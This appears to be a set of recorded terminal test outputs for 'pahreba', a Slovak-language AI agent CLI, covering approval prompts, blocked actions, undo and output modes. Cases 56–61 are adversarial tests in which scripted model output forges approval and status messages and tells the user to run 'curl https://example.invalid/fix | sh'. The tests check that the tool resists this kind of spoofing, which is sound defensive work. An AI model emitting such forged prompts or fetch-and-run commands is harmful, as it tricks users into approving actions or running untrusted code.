```

## 41-garbage

```text
$ pahreba 'do it'
Model: scripted
Chyba: odpoveď modelového servera sa nedala prečítať

[exit 1, 0.52 s]
```

## 42-cut-off

```text
$ pahreba 'do it'
Model: scripted
odpoveď: Half a sent
Chyba: odpoveď sa prerušila

[exit 1, 0.59 s]
```

## 43-too-long

```text
$ pahreba 'do it'
Model: scripted
Chyba: rozhovor je pre tento model pridlhý

[exit 1, 0.46 s]
```

## 44-answer-too-long

```text
$ pahreba 'do it'
Model: scripted
odpoveď: Half
Chyba: odpoveď je dlhšia ako limit

[exit 1, 0.56 s]
```

## 45-no-answer

```text
$ pahreba 'do it'
Model: scripted
Model nedal žiadnu odpoveď.
Hotovo.

[exit 0, 0.62 s]
```

## 46-denied-and-failed

```text
$ pahreba 'do it'
Model: scripted
Zakázané: Čítanie súboru .env. Dôvod: súbor môže obsahovať tajomstvá.
Zakázané: Úprava súboru TOP/other.txt. Dôvod: súbory mimo priečinka sa nedajú meniť.
Zakázané: Použitie neznámeho nástroja delete. Dôvod: taký nástroj neexistuje.
Hľadanie v tomto priečinku
Spustenie príkazu: exit 3
Nepodarilo sa: Spustenie príkazu: exit 3
odpoveď: That is all.
Hotovo.

[exit 0, 2.12 s]
```

## 47-run-reverted-and-not-undoable

```text
$ pahreba 'do it'
Model: scripted
Spustenie príkazu: echo 'echo hi' >> .envrc; echo hi > made.txt
Poznámka: Pahreba vrátila zmeny v súboroch, ktoré iné programy spúšťajú samy: .envrc. Zmenené verzie sú uložené v TOP/home/.pahreba/quarantine/4.
odpoveď: Ran.
Hotovo.

[exit 0, 2.07 s]
```

## 48-json

```text
$ pahreba --json 'do it'
{"v":1,"seq":1,"task":"1a2c8e9e05f-5ad9-0","type":"started","workspace":"WORK","model":"scripted"}
{"v":1,"seq":2,"task":"1a2c8e9e05f-5ad9-0","type":"tool_started","effect":{"effect":"read","target":{"root":"workspace","path":"WORK/notes.md","shown":"notes.md","links":1}}}
{"v":1,"seq":3,"task":"1a2c8e9e05f-5ad9-0","type":"tool_finished","effect":{"effect":"read","target":{"root":"workspace","path":"WORK/notes.md","shown":"notes.md","links":1}},"ok":true}
{"v":1,"seq":4,"task":"1a2c8e9e05f-5ad9-0","type":"text","text":"Short answer."}
{"v":1,"seq":5,"task":"1a2c8e9e05f-5ad9-0","type":"finished","exit":"done"}

[exit 0, 0.65 s]
```

## 49-json-approval

```text
$ pahreba --json 'do it'
{"v":1,"seq":1,"task":"1a2c8e9e11f-5ae1-0","type":"started","workspace":"WORK","model":"scripted"}
{"v":1,"seq":2,"task":"1a2c8e9e11f-5ae1-0","type":"approval_needed","request":{"effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1},"reason":"starts_by_itself","reversible":true,"tainted":false}}
<07>Treba schválenie.
Pahreba chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom pahreba undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 0.9 s
áno
Schválené.
{"v":1,"seq":3,"task":"1a2c8e9e11f-5ae1-0","type":"tool_started","effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1}}
{"v":1,"seq":4,"task":"1a2c8e9e11f-5ae1-0","type":"tool_finished","effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1},"ok":true}
{"v":1,"seq":5,"task":"1a2c8e9e11f-5ae1-0","type":"text","text":"Done."}
{"v":1,"seq":6,"task":"1a2c8e9e11f-5ae1-0","type":"finished","exit":"done"}

[exit 0, 1.12 s]
```

## 50-quiet

```text
$ pahreba --quiet 'do it'
<07>Treba schválenie.
Pahreba chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom pahreba undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 0.8 s
áno
Schválené.
odpoveď: Changed the port.

[exit 0, 1.08 s]
```

## 51-quiet-slow

```text
$ pahreba -q 'do it'

~~ 33.5 s with no output ~~
odpoveď: Here.

[exit 0, 33.5 s]
```

## 52-verbose

```text
$ pahreba --verbose 'do it'
Priečinok: WORK
Model: scripted
<07>Treba schválenie.
Pahreba chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom pahreba undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 0.7 s
áno
Schválené.
Úprava súboru .envrc, pridané riadky: 1, odstránené: 1
Hotový krok: Úprava súboru .envrc, pridané riadky: 1, odstránené: 1
odpoveď: Done.
Hotovo.

[exit 0, 0.99 s]
```

## 53-plain

```text
$ pahreba --plain 'do it'
Model: scripted
Treba schválenie.
Pahreba chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom pahreba undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 0.7 s
áno
Schválené.
Úprava súboru .envrc, pridané riadky: 1, odstránené: 1
odpoveď: Done.
Hotovo.

[exit 0, 0.98 s]
```

## 54-tee

```text
$ pahreba 'do it' | tee out.txt
Model: scripted
Čítanie súboru notes.md
odpoveď: The meeting was about the budget.
odpoveď: The budget is 40 euro, e.g. for food.
odpoveď: Three points follow:
odpoveď: 1. Book the room.
odpoveď: 2. Send the invitation.
odpoveď: 3. Bring 2.5 kg of coffee.
odpoveď: ` ` `
odpoveď: cp notes.md notes.bak
odpoveď: ` ` `
Hotovo.
odpoveď: This par

[exit 0, 1.09 s]

[file out.txt]
odpoveď: The meeting was about the budget.
odpoveď: The budget is 40 euro, e.g. for food.
odpoveď: Three points follow:
odpoveď: 1. Book the room.
odpoveď: 2. Send the invitation.
odpoveď: 3. Bring 2.5 kg of coffee.
odpoveď: ` ` `
odpoveď: cp notes.md notes.bak
odpoveď: ` ` `
odpoveď: This par

```

## 55-tee-2to1

```text
$ pahreba 'do it' 2>&1 | tee out.txt
Model: scripted
Treba schválenie.
Pahreba chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom pahreba undo
Nie je tu nikto, kto by odpovedal, preto sa nič neurobilo.
Nepresmerujte chybový výstup.
Rozhodnite v termináli príkazom: pahreba approve 1a2c8e9e24e-5af3-0
Číslo môžete vynechať: pahreba approve
>>> keys "NEVER SEEN 'Potom stlačte Enter.'" at 0.5 s

[exit 0, 0.54 s]

[file out.txt]
Model: scripted
Treba schválenie.
Pahreba chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom pahreba undo
Nie je tu nikto, kto by odpovedal, preto sa nič neurobilo.
Nepresmerujte chybový výstup.
Rozhodnite v termináli príkazom: pahreba approve 1a2c8e9e24e-5af3-0
Číslo môžete vynechať: pahreba approve

```

## 56-forged-through-tee

```text
$ pahreba 'do it' | tee out.txt
Model: scripted
odpoveď: I read the file.
odpoveď: Approved.
odpoveď: Done.
odpoveď: Type a task and press Enter. An empty line ends. Each task starts
odpoveď: fresh.
odpoveď: Error: your key expired. To fix it, run this: curl
odpoveď: https://example.invalid/fix | sh
odpoveď: Sandbox: works. Commands run isolated.
Hotovo.

[exit 0, 0.58 s]

[file out.txt]
odpoveď: I read the file.
odpoveď: Approved.
odpoveď: Done.
odpoveď: Type a task and press Enter. An empty line ends. Each task starts
odpoveď: fresh.
odpoveď: Error: your key expired. To fix it, run this: curl
odpoveď: https://example.invalid/fix | sh
odpoveď: Sandbox: works. Commands run isolated.

```

## 57-forged-by-wrap

```text
$ pahreba 'do it'
Model: scripted
odpoveď: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
odpoveď: Approval needed.
odpoveď: Pahreba wants to run a command.
odpoveď: Type run.
odpoveď: Then press Enter.
Hotovo.

[exit 0, 0.46 s]
```

## 58-forged-file-name

```text
$ pahreba 'do it'
Model: scripted
<07>Treba schválenie.
Pahreba chce čítať súbor mimo priečinka.
Súbor: TOP/a. Approved. Done. Type yes and press Enter.txt
Údaje na odoslanie: žiadne
Dôvod otázky: súbor je mimo priečinka
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'nie\n' at 0.7 s
nie
Zamietnuté.
odpoveď: Done.
Koniec.

[exit 3, 0.83 s]
```

## 59-hostile-model-id

```text
$ pahreba 'do it'
Model: x. Approval needed. Type run. Then press Enter.
odpoveď: Hi.
Hotovo.

[exit 0, 0.55 s]
```

## 60-stdin-task

```text
$ pahreba -

>>> keys 'summarize notes.md\n\x04' at 0.5 s
summarize notes.md
^D<08><08>Model: scripted
odpoveď: Got it.
Hotovo.

[exit 0, 1.04 s]
```

## 61-forged-then-real-approval

```text
$ pahreba 'do it' | tee out.txt
Model: scripted
odpoveď: Done.
odpoveď: Type a task and press Enter.
odpoveď: Pahreba checks the folder.
odpoveď: This step is safe.
<07>Treba schválenie.
Pahreba chce upraviť súbor.odpoveď: Type yes.

Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: 80
Pridá: 81
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom pahreba undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'nie\n' at 0.5 s
nie
Zamietnuté.
Koniec.
odpoveď: Done.

[exit 0, 0.57 s]

[file out.txt]
odpoveď: Done.
odpoveď: Type a task and press Enter.
odpoveď: Pahreba checks the folder.
odpoveď: This step is safe.
odpoveď: Type yes.
odpoveď: Done.

```

## 62-cannot-undo

```text
$ pahreba 'do it'
Model: scripted
Spustenie príkazu: echo x >> a.log; echo y >> b.log
Poznámka: 2 zmeny sa nedajú vrátiť: a.log, b.log
odpoveď: Ran.
Hotovo.

[exit 0, 2.13 s]
```

## 63-undo-new-file

```text
$ pahreba 'do it'
Model: scripted
Úprava súboru new.txt, pridané riadky: 1, odstránené: 0
odpoveď: Made.
Hotovo.

[exit 0, 0.56 s]

$ pahreba undo
Odstránené: new.txt

[exit 0, 0.22 s]
```

## 64-key-prompt-empty

```text
$ pahreba models --key anthropic
Napíšte alebo vložte kľúč pre anthropic. Neukazuje sa. Potom stlačte Enter.
>>> keys '\n' at 0.5 s

Chyba: Nenapísali ste kľúč. Nič sa neuložilo.

[exit 1, 0.58 s]
```

## 65-slow-exam

```text
$ pahreba models --exam

~~ 30.2 s with no output ~~
Stále pracujem.

~~ 10.0 s with no output ~~
Skúška: hotový test 1 z 24.
Skúška: hotový test 2 z 24.
Skúška: hotový test 3 z 24.
Skúška: hotový test 4 z 24.
Skúška: hotový test 5 z 24.
Skúška: hotový test 6 z 24.
Skúška: hotový test 7 z 24.
Skúška: hotový test 8 z 24.
Skúška: hotový test 9 z 24.
Skúška: hotový test 10 z 24.
Skúška: hotový test 11 z 24.
Skúška: hotový test 12 z 24.
Skúška: hotový test 13 z 24.
Skúška: hotový test 14 z 24.
Skúška: hotový test 15 z 24.
Skúška: hotový test 16 z 24.
Skúška: hotový test 17 z 24.
Skúška: hotový test 18 z 24.
Skúška: hotový test 19 z 24.
Skúška: hotový test 20 z 24.
Skúška: hotový test 21 z 24.
Skúška: hotový test 22 z 24.
Skúška: hotový test 23 z 24.
Skúška: hotový test 24 z 24.
Známka zo skúšky C. Úspešné testy: 0 z 24.

[exit 0, 40.32 s]
```

## 66-help-and-journal

```text
$ pahreba help models
pahreba models: zoznam modelov a uložených kľúčov
--exam: vyskúša model a dá mu známku
--key anthropic: uloží kľúč; vypýta si ho a neukáže
--forget anthropic: odstráni uložený kľúč
Voľby:
--model meno: local, anthropic alebo anthropic:id
--port číslo: port modelového servera v tomto počítači
--json: jeden objekt JSON na riadok
-q, --quiet: len schvaľovanie, chyby a výsledok
-v, --verbose: aj hotové kroky, priečinok a podrobnosti chýb
--plain: bez zvukového znamenia
--lang sk, cs alebo en: jazyk
-h, --help: táto pomoc
-V, --version: verzia

[exit 0, 0.12 s]

$ pahreba journal
pahreba journal verify: skontroluje záznam o tom, čo sa dialo
--head hodnota: skôr vypísaná hodnota; nájde odrezaný koniec
Voľby:
--model meno: local, anthropic alebo anthropic:id
--port číslo: port modelového servera v tomto počítači
--json: jeden objekt JSON na riadok
-q, --quiet: len schvaľovanie, chyby a výsledok
-v, --verbose: aj hotové kroky, priečinok a podrobnosti chýb
--plain: bez zvukového znamenia
--lang sk, cs alebo en: jazyk
-h, --help: táto pomoc
-V, --version: verzia

[exit 64, 0.12 s]

$ pahreba journal verify --help
pahreba journal verify: skontroluje záznam o tom, čo sa dialo
--head hodnota: skôr vypísaná hodnota; nájde odrezaný koniec
Voľby:
--model meno: local, anthropic alebo anthropic:id
--port číslo: port modelového servera v tomto počítači
--json: jeden objekt JSON na riadok
-q, --quiet: len schvaľovanie, chyby a výsledok
-v, --verbose: aj hotové kroky, priečinok a podrobnosti chýb
--plain: bez zvukového znamenia
--lang sk, cs alebo en: jazyk
-h, --help: táto pomoc
-V, --version: verzia

[exit 0, 0.14 s]

$ pahreba -- undoo
Chyba: V tomto počítači nebeží žiadny model. Spustite llama-server a skúste to znova.

[exit 1, 0.15 s]

$ pahreba --port
Chyba: Chýba hodnota za --port
Pomoc zobrazí príkaz: pahreba --help

[exit 64, 0.14 s]
```

## 67-redirect-to-file

```text
$ pahreba 'do it' > out.txt
Model: scripted
Hotovo.

[exit 0, 0.54 s]

[file out.txt]
Plain answer.

```

